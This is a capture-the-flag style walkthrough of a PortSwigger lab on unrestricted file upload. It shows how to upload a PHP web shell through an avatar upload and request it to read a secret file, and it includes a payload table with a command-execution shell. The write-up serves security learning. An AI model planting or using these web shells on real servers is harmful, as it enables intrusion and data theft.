---
title: "File Upload: RCE via Web Shell Upload (PHP)"
date: 2026-02-06 09:26:00 +0700
categories: [BSCP, File Upload]
tags: [portswigger, web-security-academy, lab, file-upload, rce, web-shell, php]
toc: true
---

**Source:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/file-upload)  
**Level:** Apprentice  
**Status:** Not solved

---

## Summary

| Field | Value |
|-------|-------|
| **Vulnerability** | No validation on uploaded files before storage |
| **Attack surface** | Avatar image upload function |
| **Objective** | Upload a PHP web shell and exfiltrate `/home/carlos/secret` |
| **Credentials** | `wiener:peter` |

The application stores uploaded files on the server's filesystem without validating content or extension. Uploading a `.php` file allows remote code execution. The file is served from `/files/avatars/`, so requesting the uploaded PHP file triggers execution.

---

## Solution Walkthrough

### Phase 1: Discovery

**Objective:** Identify the upload function and how uploaded files are served.

1. Proxy traffic through Burp Suite.
2. Log in with `wiener:peter`.
3. Go to your account page and notice the **avatar upload** option.
4. Upload an arbitrary image (e.g. a valid JPEG).
5. Return to the account page—the avatar preview confirms the file was stored.
6. In **Proxy > HTTP history**:
   - Open the filter bar → **Filter by MIME type** → enable **Images**.
   - Find the request that fetches your uploaded image.
   - Note the path: `GET /files/avatars/<YOUR-IMAGE>`.
   - Send this request to **Burp Repeater**.

### Phase 2: Exploitation

**Objective:** Upload a PHP web shell and retrieve Carlos's secret.

**Step 1: Create the PHP web shell**

Create a file `exploit.php` with:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

**Step 2: Upload the web shell**

1. Use the avatar upload function to upload `exploit.php`.
2. Confirm the success message in the response—the file is stored under `/files/avatars/`.

**Step 3: Execute the web shell**

1. In Burp Repeater, use the request that loads the avatar.
2. Change the path to point to your PHP file:

   ```
   GET /files/avatars/exploit.php HTTP/1.1
   ```

3. Send the request. The server executes the PHP script and returns the contents of `/home/carlos/secret` in the response.
4. Copy the secret and submit it using the button in the lab banner to solve the lab.

---

## Key Concepts

### Unrestricted file upload

When the server stores user-uploaded files without:

- Checking file type (extension, MIME type, magic bytes)
- Sanitizing filename
- Isolating uploads from executable contexts

…an attacker can upload executable content (e.g. PHP, JSP, ASP) and execute it by requesting the file.

### Web shell

A script that runs on the server and executes attacker-controlled code. A minimal PHP web shell:

```php
<?php echo file_get_contents('/path/to/target'); ?>
```

or for arbitrary command execution:

```php
<?php system($_GET['cmd']); ?>
```

### Upload path = execution path

If uploaded files are stored under the web root and served by the application, requesting `/files/avatars/exploit.php` causes the server to interpret and execute the PHP code.

---

## Payload reference

| Purpose | Content |
|---------|---------|
| Read file | `<?php echo file_get_contents('/home/carlos/secret'); ?>` |
| Arbitrary command | `<?php system($_GET['cmd']); ?>` (then `?cmd=whoami`) |

---

## References

- [File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [Remote code execution via web shell upload (lab)](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload)
